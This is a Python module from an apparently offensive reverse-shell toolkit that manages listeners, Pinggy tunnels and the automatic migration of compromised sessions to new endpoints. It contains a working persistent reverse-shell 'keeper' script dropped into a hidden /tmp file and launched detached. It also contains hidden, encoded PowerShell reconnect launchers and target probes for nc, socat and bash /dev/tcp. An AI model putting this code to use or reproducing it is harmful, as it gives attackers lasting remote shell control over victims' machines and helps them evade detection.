"""Reverse-shell channels: listener, Pinggy tunnel and zero-downtime free-tier migration."""

from __future__ import annotations

import contextlib
import json
import secrets
import shlex
import threading
import time
from dataclasses import dataclass, field

from .payloads import default_payloads, payload_catalog
from .shells import ShellListener, ShellSession
from .stores import AUDIT, utc_iso
from .tunnels import Tunnel, TunnelManager, TunnelSpec

_TRANSPORTS = ("tcp", "tls")
_WINDOWS_SHELLS = ("powershell", "cmd")
_MIGRATION_TOOLS: dict[str, tuple[tuple[str, str], ...]] = {
    "tcp": (
        ("python3", "python3_reconnect"),
        ("socat", "socat_reconnect"),
        ("bash", "bash_dev_tcp_reconnect"),
        ("ncat", "ncat_e_reconnect"),
        ("nc", "nc_mkfifo_reconnect"),
        ("node", "node_reconnect"),
    ),
    "tls": (
        ("python3", "python3_tls_reconnect"),
        ("socat", "socat_tls_reconnect"),
        ("openssl", "openssl_tls_reconnect"),
        ("ncat", "ncat_tls_reconnect"),
    ),
}

KEEPER_SCRIPT = """\
import hashlib, json, os, socket, ssl, subprocess, sys, threading, time

CONFIG = sys.argv[1]
PIDFILE = sys.argv[2]

try:
    with open(PIDFILE, "w") as handle:
        handle.write(str(os.getpid()))
except OSError:
    pass


def read_config():
    with open(CONFIG, "r") as handle:
        cfg = json.load(handle)
    return str(cfg["host"]), int(cfg["port"]), bool(cfg.get("tls", False))


def config_signature():
    try:
        with open(CONFIG, "rb") as handle:
            return hashlib.sha256(handle.read()).hexdigest()
    except OSError:
        return None


while True:
    try:
        host, port, use_tls = read_config()
    except Exception:
        time.sleep(1)
        continue
    sock = None
    try:
        sock = socket.create_connection((host, port), timeout=15)
        if use_tls:
            sock = ssl._create_unverified_context().wrap_socket(
                sock, server_hostname=host
            )
        sock.settimeout(None)
    except Exception:
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass
        time.sleep(1)
        continue
    signature = config_signature()
    child = subprocess.Popen(
        ["/bin/sh"],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        bufsize=0,
    )
    stop_watch = threading.Event()

    def socket_to_child(sock=sock, child=child, stop_watch=stop_watch):
        try:
            while not stop_watch.is_set():
                data = sock.recv(65536)
                if not data:
                    break
                view = memoryview(data)
                while view:
                    written = os.write(child.stdin.fileno(), view)
                    view = view[written:]
        except Exception:
            pass
        try:
            child.stdin.close()
        except Exception:
            pass

    def child_to_socket(sock=sock, child=child, stop_watch=stop_watch):
        try:
            while not stop_watch.is_set():
                data = os.read(child.stdout.fileno(), 65536)
                if not data:
                    break
                sock.sendall(data)
        except Exception:
            pass
        try:
            sock.shutdown(socket.SHUT_WR)
        except Exception:
            pass

    def watch(child=child, sock=sock, signature=signature, stop_watch=stop_watch):
        while not stop_watch.is_set() and child.poll() is None:
            if config_signature() != signature:
                time.sleep(0.25)
                try:
                    sock.shutdown(socket.SHUT_RDWR)
                except Exception:
                    pass
                try:
                    child.terminate()
                except Exception:
                    pass
                return
            time.sleep(0.3)

    pumps = [
        threading.Thread(target=socket_to_child, daemon=True),
        threading.Thread(target=child_to_socket, daemon=True),
    ]
    for pump in pumps:
        pump.start()
    watcher = threading.Thread(target=watch, daemon=True)
    watcher.start()
    try:
        child.wait()
    except KeyboardInterrupt:
        pass
    stop_watch.set()
    try:
        sock.shutdown(socket.SHUT_RDWR)
    except Exception:
        pass
    try:
        sock.close()
    except Exception:
        pass
    watcher.join(timeout=2)
    for pump in pumps:
        pump.join(timeout=1)
    time.sleep(0.2)
"""


def _keeper_paths(channel_id: str) -> dict[str, str]:
    base = f"/tmp/.pgxkeeper_{channel_id}"
    return {"script": base + ".py", "config": base + ".json", "pid": base + ".pid"}


def _probe_migration_context(session: ShellSession, channel_id: str) -> dict[str, object]:
    paths = _keeper_paths(channel_id)
    probe = (
        "printf 'PGXPWD:'; pwd 2>/dev/null; "
        "for c in python3 socat bash openssl ncat nc node; do "
        'command -v $c >/dev/null 2>&1 && echo "PGXTOOL:$c"; done; '
        f'if [ -s {paths["pid"]} ] && kill -0 "$(cat {paths["pid"]})" 2>/dev/null; then '
        "echo PGXKEEPER:alive; else echo PGXKEEPER:down; fi"
    )
    result = session.execute(probe, timeout=15, shell="posix")
    if result.get("timed_out") or result.get("session_closed"):
        raise RuntimeError("target probe timed out during migration")
    output = str(result.get("output", ""))
    cwd: str | None = None
    tools: list[str] = []
    keeper_alive = False
    for raw_line in output.splitlines():
        line = raw_line.strip()
        if line.startswith("PGXPWD:"):
            cwd = line[len("PGXPWD:") :].strip() or None
        elif line.startswith("PGXTOOL:"):
            tools.append(line[len("PGXTOOL:") :].strip())
        elif line == "PGXKEEPER:alive":
            keeper_alive = True
    return {"cwd": cwd, "tools": tools, "keeper_alive": keeper_alive}


def _build_posix_migration(
    session: ShellSession, channel_id: str, host: str, port: int, transport: str
) -> dict[str, object]:
    context = _probe_migration_context(session, channel_id)
    tools = set(context["tools"])  # type: ignore[arg-type]
    cwd = context["cwd"]
    paths = _keeper_paths(channel_id)
    config = json.dumps({"host": host, "port": port, "tls": transport == "tls"}, sort_keys=True)
    if "python3" in tools:
        if context["keeper_alive"]:
            launcher = (
                f"printf '%s' {shlex.quote(config)} > {paths['config']}.tmp && "
                f"mv {paths['config']}.tmp {paths['config']}\n"
                "echo PGXMIGRATE:keeper_update\n"
            )
            return {"kind": "posix", "method": "keeper_update", "cwd": cwd, "launcher": launcher}
        launcher = (
            f"cat > {paths['script']} <<'PGXKEEPER'\n"
            f"{KEEPER_SCRIPT}"
            "PGXKEEPER\n"
            f"printf '%s' {shlex.quote(config)} > {paths['config']}\n"
            "if command -v setsid >/dev/null 2>&1; then\n"
            f"  setsid python3 {paths['script']} {paths['config']} {paths['pid']} "
            ">/dev/null 2>&1 </dev/null &\n"
            "else\n"
            f"  nohup python3 {paths['script']} {paths['config']} {paths['pid']} "
            ">/dev/null 2>&1 </dev/null &\n"
            "fi\n"
            "echo PGXMIGRATE:keeper_launch\n"
        )
        return {"kind": "posix", "method": "keeper_launch", "cwd": cwd, "launcher": launcher}

    chosen: tuple[str, str] | None = None
    for tool, payload_name in _MIGRATION_TOOLS[transport]:
        if tool in tools and tool != "python3":
            chosen = (tool, payload_name)
            break
    if chosen is None:
        raise RuntimeError(
            "no usable reconnect mechanism found on target "
            "(python3/socat/bash/ncat/nc/node required)"
        )
    payload_name = chosen[1]
    command = payload_catalog(host, port, transport=transport, names=[payload_name])[payload_name][
        "command"
    ]
    launcher = (
        f"CMD={shlex.quote(command)}\n"
        "if command -v setsid >/dev/null 2>&1; then\n"
        '  setsid sh -c "$CMD" >/dev/null 2>&1 </dev/null &\n'
        "else\n"
        '  nohup sh -c "$CMD" >/dev/null 2>&1 </dev/null &\n'
        "fi\n"
        "echo PGXMIGRATE:payload:$!\n"
    )
    return {
        "kind": "posix",
        "method": f"payload_{payload_name}",
        "cwd": cwd,
        "launcher": launcher,
    }


def _build_windows_migration(host: str, port: int, transport: str) -> dict[str, object]:
    name = (
        "powershell_tls_encoded_reconnect" if transport == "tls" else "powershell_encoded_reconnect"
    )
    command = payload_catalog(host, port, transport=transport, names=[name])[name]["command"]
    encoded = command.split("-EncodedCommand ", 1)[1]
    launcher = (
        'Start-Process -FilePath "powershell" -WindowStyle Hidden '
        f'-ArgumentList "-NoProfile","-EncodedCommand","{encoded}"\n'
        'Write-Output "PGXMIGRATE:payload:started"\n'
    )
    return {"kind": "windows", "method": name, "cwd": None, "launcher": launcher}


def _launch_migration(session: ShellSession, context: dict[str, object]) -> None:
    if context["kind"] != "windows":
        shell = "posix"
    elif session.shell_hint == "cmd":
        shell = "cmd"
    else:
        shell = "powershell"
    result = session.run_script(str(context["launcher"]), timeout=25, shell=shell)
    if result.get("timed_out") or result.get("session_closed"):
        raise RuntimeError("migration launcher timed out")
    if result.get("exit_code") not in (None, 0):
        output = str(result.get("output", "")).strip()[:200]
        raise RuntimeError(
            f"migration launcher failed with exit {result.get('exit_code')}: {output}"
        )


def _wait_new_sessions(
    listener: ShellListener, baseline_ids: set[str], timeout: float
) -> list[ShellSession]:
    deadline = time.monotonic() + max(1.0, timeout)
    while time.monotonic() < deadline:
        fresh = [item for item in listener.alive_sessions() if item.id not in baseline_ids]
        if fresh:
            return fresh
        time.sleep(0.2)
    return []


@dataclass
class ReverseShellChannel:
    id: str
    transport: str
    listener: ShellListener
    tunnel: Tunnel
    created_at: float
    initial_endpoint: dict[str, object] | None
    auto_renew: bool = True
    renew_before_seconds: float = 120.0
    lock: threading.Lock = field(default_factory=threading.Lock)
    renew_lock: threading.Lock = field(default_factory=threading.Lock)
    history: list[dict[str, object]] = field(default_factory=list)

    def endpoint(self) -> dict[str, object] | None:
        return self.tunnel.public_endpoint()

    def payloads(self, names: list[str] | None = None) -> dict[str, dict[str, str]]:
        endpoint = self.endpoint()
        if not endpoint:
            return {}
        host = str(endpoint["host"])
        port = int(endpoint["port"])
        if names:
            return payload_catalog(host, port, transport=self.transport, names=names)
        return default_payloads(host, port, self.transport)

    @property
    def renewal_mode(self) -> str:
        if not self.auto_renew:
            return "off"
        if self.tunnel.spec.token:
            return "tunnel"
        return "migration"

    def snapshot(self, include_payloads: bool = True) -> dict[str, object]:
        tunnel = self.tunnel
        endpoint = tunnel.public_endpoint()
        initial = self.initial_endpoint
        rotated = bool(endpoint and initial and endpoint != initial)
        listener = self.listener.snapshot()
        payloads = self.payloads() if include_payloads and endpoint else {}
        deadline = tunnel.renew_deadline() if self.auto_renew else None
        now = time.time()
        with self.lock:
            history = list(self.history)[-6:]
        return {
            "channel_id": self.id,
            "transport": self.transport,
            "encrypted": self.transport == "tls",
            "state": "ready" if endpoint else "waiting_for_tunnel",
            "created_at": utc_iso(self.created_at),
            "endpoint": endpoint,
            "endpoint_rotated": rotated,
            "initial_endpoint": initial,
            "auto_renew": self.auto_renew,
            "renewal_mode": self.renewal_mode,
            "renew_before_seconds": int(self.renew_before_seconds),
            "renew_at": utc_iso(deadline) if deadline is not None else None,
            "renew_due_in_seconds": max(0, int(deadline - now)) if deadline is not None else None,
            "tunnel_id": tunnel.id,
            "tunnel_history": history,
            "listener": listener,
            "tunnel": tunnel.snapshot(),
            "payloads": payloads,
            "warning": (
                "endpoint rotated; active sessions are migrated automatically (see tunnel_history) "
                "or re-deliver a fresh payload from payloads"
                if rotated
                else None
            ),
        }

    def stop(self) -> None:
        try:
            self.listener.stop()
        finally:
            self.tunnel.stop()


class ChannelManager:
    def __init__(self, tunnels: TunnelManager) -> None:
        self._tunnels = tunnels
        self._channels: dict[str, ReverseShellChannel] = {}
        self._lock = threading.Lock()
        self._renewers: dict[str, threading.Thread] = {}
        self._renewer_stops: dict[str, threading.Event] = {}

    def start(
        self,
        transport: str = "tcp",
        local_port: int | None = None,
        token: str | None = None,
        ip_whitelist: list[str] | None = None,
        auto_reconnect: bool = True,
        auto_renew: bool = True,
        renew_before_seconds: float = 120.0,
        wait_seconds: float = 30.0,
    ) -> ReverseShellChannel:
        if transport not in _TRANSPORTS:
            raise ValueError(f"transport must be one of {_TRANSPORTS}")
        listener = ShellListener(port=local_port or 0, encrypted=(transport == "tls"))
        spec = TunnelSpec(
            kind=transport,
            local_port=listener.port,
            token=token,
            ip_whitelist=tuple(ip_whitelist or ()),
        )
        # Free-tier channels disable tunnel-level auto_renew: the channel renewer performs
        # zero-downtime migration through a second tunnel and a target-side keeper.
        tunnel_level_renew = auto_renew and token is not None
        try:
            tunnel = self._tunnels.start(
                spec,
                auto_reconnect=auto_reconnect,
                auto_renew=tunnel_level_renew,
                renew_before_seconds=renew_before_seconds,
                wait_seconds=wait_seconds,
            )
            endpoint = tunnel.wait_for_endpoint(max(1.0, wait_seconds))
        except Exception:
            listener.stop()
            raise

        if endpoint is None:
            recent = tunnel.snapshot()["recent_lines"]
            listener.stop()
            tunnel.stop()
            raise RuntimeError(
                "reverse-shell tunnel did not publish an endpoint: "
                + "; ".join(str(line) for line in recent[-4:])
            )

        channel = ReverseShellChannel(
            id="rs-" + secrets.token_hex(3),
            transport=transport,
            listener=listener,
            tunnel=tunnel,
            created_at=time.time(),
            initial_endpoint=endpoint,
            auto_renew=auto_renew,
            renew_before_seconds=renew_before_seconds,
        )
        channel.history.append(
            {
                "tunnel_id": tunnel.id,
                "endpoint": endpoint,
                "at": utc_iso(),
                "reason": "start",
                "new_sessions": [],
            }
        )
        with self._lock:
            self._channels[channel.id] = channel
        AUDIT.record(
            "reverse_shell_start",
            channel_id=channel.id,
            transport=transport,
            listener_port=listener.port,
            tunnel_id=tunnel.id,
            endpoint=endpoint,
            encrypted=(transport == "tls"),
            auto_renew=auto_renew,
            renewal_mode=channel.renewal_mode,
        )
        if auto_renew and token is None:
            self._start_renewer(channel)
        return channel

    def _start_renewer(self, channel: ReverseShellChannel) -> None:
        stop_event = threading.Event()
        thread = threading.Thread(
            target=self._renewer_loop,
            args=(channel.id, stop_event),
            name=f"renew-{channel.id}",
            daemon=True,
        )
        with self._lock:
            self._renewers[channel.id] = thread
            self._renewer_stops[channel.id] = stop_event
        thread.start()

    def _renewer_loop(self, channel_id: str, stop_event: threading.Event) -> None:
        while not stop_event.is_set():
            if stop_event.wait(1.0):
                return
            try:
                with self._lock:
                    channel = self._channels.get(channel_id)
                if channel is None:
                    return
                if not channel.auto_renew or channel.tunnel.spec.token:
                    continue
                due = channel.tunnel.renew_due_in()
                if due is None or due > 0.0:
                    continue
                _, result = self.renew(
                    channel_id, wait_seconds=30.0, trigger="auto", blocking=False
                )
                if not result.get("renewed"):
                    stop_event.wait(30.0)
            except Exception as exc:
                AUDIT.record(
                    "reverse_shell_renew_error",
                    channel_id=channel_id,
                    trigger="auto",
                    error=str(exc),
                )
                stop_event.wait(5.0)

    def _stop_renewer(self, channel_id: str) -> None:
        event = self._renewer_stops.pop(channel_id, None)
        thread = self._renewers.pop(channel_id, None)
        if event is not None:
            event.set()
        if thread is not None and thread.is_alive() and thread is not threading.current_thread():
            thread.join(timeout=3)

    def get(self, channel_id: str) -> ReverseShellChannel:
        with self._lock:
            channel = self._channels.get(channel_id)
        if channel is None:
            raise KeyError(f"unknown channel_id {channel_id!r}")
        return channel

    def stop(self, channel_id: str) -> None:
        channel = self.get(channel_id)
        self._stop_renewer(channel_id)
        try:
            channel.stop()
        finally:
            with self._lock:
                self._channels.pop(channel_id, None)
        AUDIT.record("reverse_shell_stop", channel_id=channel_id)

    def list(self, include_payloads: bool = False) -> list[dict[str, object]]:
        with self._lock:
            channels = list(self._channels.values())
        return [channel.snapshot(include_payloads=include_payloads) for channel in channels]

    def all_sessions(self, channel_id: str | None = None) -> list[ShellSession]:
        if channel_id:
            return self.get(channel_id).listener.alive_sessions()
        with self._lock:
            channels = list(self._channels.values())
        sessions: list[ShellSession] = []
        for channel in channels:
            sessions.extend(channel.listener.alive_sessions())
        return sessions

    def session_snapshots(self, channel_id: str | None = None) -> list[dict[str, object]]:
        if channel_id:
            _, sessions = self.get(channel_id).listener.epoch_and_sessions()
            return sessions
        with self._lock:
            channels = list(self._channels.values())
        result: list[dict[str, object]] = []
        for channel in channels:
            _, sessions = channel.listener.epoch_and_sessions()
            result.extend(sessions)
        return result

    def find_session(self, session_id: str) -> ShellSession:
        with self._lock:
            channels = list(self._channels.values())
        for channel in channels:
            try:
                return channel.listener.find(session_id)
            except KeyError:
                continue
        raise KeyError(f"unknown session_id {session_id!r}")

    def find_live_session(self, session_id: str) -> tuple[ShellSession, str | None]:
        """Return an alive session, optionally continuing on an unambiguous successor."""
        with self._lock:
            channels = list(self._channels.values())
        for channel in channels:
            try:
                session = channel.listener.find(session_id)
            except KeyError:
                continue
            if session.alive:
                return session, None
            successor = channel.listener.successor_for(session_id)
            if successor is not None:
                return successor, session_id
            raise RuntimeError(
                f"session {session_id} is closed and no reconnected target is alive on its "
                "channel; deliver a reconnect payload or call shell_wait"
            )
        raise KeyError(f"unknown session_id {session_id!r}")

    def renew(
        self,
        channel_id: str,
        wait_seconds: float = 25.0,
        *,
        trigger: str = "manual",
        blocking: bool = True,
    ) -> tuple[ReverseShellChannel, dict[str, object]]:
        channel = self.get(channel_id)
        if blocking:
            acquired = channel.renew_lock.acquire(timeout=max(1.0, min(wait_seconds, 120.0) + 70.0))
        else:
            acquired = channel.renew_lock.acquire(blocking=False)
        if not acquired:
            return channel, {
                "renewed": False,
                "migrated": False,
                "mode": "busy",
                "trigger": trigger,
                "errors": ["another renewal is in progress"],
            }
        try:
            return channel, self._renew_channel_locked(channel, wait_seconds, trigger)
        finally:
            channel.renew_lock.release()

    def _renew_channel_locked(
        self, channel: ReverseShellChannel, wait_seconds: float, trigger: str
    ) -> dict[str, object]:
        old_tunnel = channel.tunnel
        bound_wait = max(5.0, min(float(wait_seconds), 120.0))
        old_endpoint = old_tunnel.public_endpoint()
        result: dict[str, object] = {
            "renewed": False,
            "migrated": False,
            "mode": "failed",
            "trigger": trigger,
            "old_tunnel_id": old_tunnel.id,
            "new_tunnel_id": None,
            "old_endpoint": old_endpoint,
            "new_endpoint": None,
            "sessions_launched": [],
            "new_sessions": [],
            "cwd_restored": False,
            "methods": {},
            "errors": [],
        }
        errors: list[str] = result["errors"]  # type: ignore[assignment]

        if old_tunnel.spec.token:
            generation = int(old_tunnel.snapshot()["url_generation"])
            old_tunnel.renew()
            renewed = old_tunnel.wait_for_generation(generation, bound_wait)
            result.update(
                renewed=renewed,
                mode="tunnel_renew" if renewed else "tunnel_renew_pending",
                new_tunnel_id=old_tunnel.id,
                new_endpoint=old_tunnel.public_endpoint(),
            )
            AUDIT.record(
                "reverse_shell_renew",
                channel_id=channel.id,
                trigger=trigger,
                mode=result["mode"],
                renewed=renewed,
                tunnel_id=old_tunnel.id,
            )
            return result

        spec = TunnelSpec(
            kind=old_tunnel.spec.kind,
            local_port=old_tunnel.spec.local_port,
            token=old_tunnel.spec.token,
            ip_whitelist=old_tunnel.spec.ip_whitelist,
            local_host=old_tunnel.spec.local_host,
        )
        new_tunnel: Tunnel | None = None
        try:
            new_tunnel = self._tunnels.start(
                spec,
                auto_reconnect=True,
                auto_renew=False,
                renew_before_seconds=channel.renew_before_seconds,
                wait_seconds=bound_wait,
            )
            new_endpoint = new_tunnel.wait_for_endpoint(bound_wait)
            if new_endpoint is None:
                raise RuntimeError("replacement tunnel did not publish an endpoint")
        except Exception as exc:
            errors.append(f"replacement tunnel failed: {exc}")
            if new_tunnel is not None:
                with contextlib.suppress(Exception):
                    self._tunnels.stop(new_tunnel.id)
            AUDIT.record(
                "reverse_shell_renew",
                channel_id=channel.id,
                trigger=trigger,
                mode="failed",
                renewed=False,
                errors=errors,
            )
            return result

        host = str(new_endpoint["host"])
        port = int(new_endpoint["port"])
        alive = channel.listener.alive_sessions()
        result["new_endpoint"] = new_endpoint
        result["new_tunnel_id"] = new_tunnel.id
        if not alive:
            with contextlib.suppress(Exception):
                self._tunnels.stop(old_tunnel.id)
            with channel.lock:
                channel.tunnel = new_tunnel
                channel.history.append(
                    {
                        "tunnel_id": new_tunnel.id,
                        "endpoint": new_endpoint,
                        "at": utc_iso(),
                        "reason": "swap",
                        "new_sessions": [],
                    }
                )
                channel.history[:] = channel.history[-20:]
            result.update(renewed=True, migrated=False, mode="swap")
            AUDIT.record(
                "reverse_shell_renew",
                channel_id=channel.id,
                trigger=trigger,
                mode="swap",
                renewed=True,
                migrated=False,
                old_tunnel_id=old_tunnel.id,
                new_tunnel_id=new_tunnel.id,
                new_endpoint=new_endpoint,
            )
            return result

        baseline_ids = {item.id for item in alive}
        launched: list[tuple[str, dict[str, object]]] = []
        for session in alive:
            if not session.alive:
                continue
            try:
                if session.shell_hint in _WINDOWS_SHELLS:
                    context = _build_windows_migration(host, port, channel.transport)
                else:
                    context = _build_posix_migration(
                        session, channel.id, host, port, channel.transport
                    )
                _launch_migration(session, context)
                launched.append((session.id, context))
                result["methods"][session.id] = context["method"]  # type: ignore[index]
            except Exception as exc:
                errors.append(f"{session.id}: {exc}")
        result["sessions_launched"] = [session_id for session_id, _ctx in launched]
        if not launched:
            errors.append("no session could be prepared for migration")
            with contextlib.suppress(Exception):
                self._tunnels.stop(new_tunnel.id)
            AUDIT.record(
                "reverse_shell_renew",
                channel_id=channel.id,
                trigger=trigger,
                mode="migration_failed",
                renewed=False,
                migrated=False,
                old_tunnel_id=old_tunnel.id,
                new_tunnel_id=new_tunnel.id,
                errors=errors,
            )
            return result

        migration_timeout = max(5.0, min(float(wait_seconds), 60.0))
        new_sessions = _wait_new_sessions(channel.listener, baseline_ids, migration_timeout)
        if not new_sessions:
            errors.append("target did not reconnect to the replacement endpoint before timeout")
            with contextlib.suppress(Exception):
                self._tunnels.stop(new_tunnel.id)
            AUDIT.record(
                "reverse_shell_renew",
                channel_id=channel.id,
                trigger=trigger,
                mode="migration_failed",
                renewed=False,
                migrated=False,
                old_tunnel_id=old_tunnel.id,
                new_tunnel_id=new_tunnel.id,
                errors=errors,
            )
            return result

        if len(alive) == 1 and len(launched) == 1:
            context = launched[0][1]
            cwd = context.get("cwd")
            if context.get("kind") == "posix" and isinstance(cwd, str) and cwd.startswith("/"):
                try:
                    newest = max(new_sessions, key=lambda item: item.connected_at)
                    newest.execute(
                        f"cd {shlex.quote(cwd)} 2>/dev/null || true", timeout=10, shell="posix"
                    )
                    result["cwd_restored"] = True
                except Exception as exc:
                    errors.append(f"cwd restore skipped: {exc}")

        with contextlib.suppress(Exception):
            self._tunnels.stop(old_tunnel.id)
        new_ids = [item.id for item in new_sessions]
        with channel.lock:
            channel.tunnel = new_tunnel
            channel.history.append(
                {
                    "tunnel_id": new_tunnel.id,
                    "endpoint": new_endpoint,
                    "at": utc_iso(),
                    "reason": "migration",
                    "new_sessions": new_ids,
                }
            )
            channel.history[:] = channel.history[-20:]
        result.update(
            renewed=True,
            migrated=True,
            mode="migration",
            new_sessions=new_ids,
        )
        AUDIT.record(
            "reverse_shell_renew",
            channel_id=channel.id,
            trigger=trigger,
            mode="migration",
            renewed=True,
            migrated=True,
            old_tunnel_id=old_tunnel.id,
            new_tunnel_id=new_tunnel.id,
            new_endpoint=new_endpoint,
            old_sessions=[item.id for item in alive],
            new_sessions=new_ids,
            methods=result["methods"],
            cwd_restored=result["cwd_restored"],
            errors=errors,
        )
        return result

    def wait_for_session(
        self,
        channel_id: str | None = None,
        timeout: float = 120.0,
        include_existing: bool = True,
    ) -> ShellSession | None:
        existing = self.all_sessions(channel_id)
        if include_existing and existing:
            return max(existing, key=lambda item: item.connected_at)
        baseline = {session.id for session in existing}
        deadline = time.monotonic() + max(0.0, timeout)
        while time.monotonic() < deadline:
            fresh = [item for item in self.all_sessions(channel_id) if item.id not in baseline]
            if fresh:
                return max(fresh, key=lambda item: item.connected_at)
            time.sleep(0.2)
        return None

    def shutdown(self) -> None:
        with self._lock:
            channels = list(self._channels.values())
            self._channels.clear()
        with self._lock:
            events = list(self._renewer_stops.values())
            threads = list(self._renewers.values())
            self._renewer_stops.clear()
            self._renewers.clear()
        for event in events:
            event.set()
        for thread in threads:
            if thread.is_alive() and thread is not threading.current_thread():
                thread.join(timeout=3)
        for channel in channels:
            stopped = False
            with contextlib.suppress(Exception):
                channel.stop()
                stopped = True
            if stopped:
                AUDIT.record("reverse_shell_stop", channel_id=channel.id, via="shutdown")
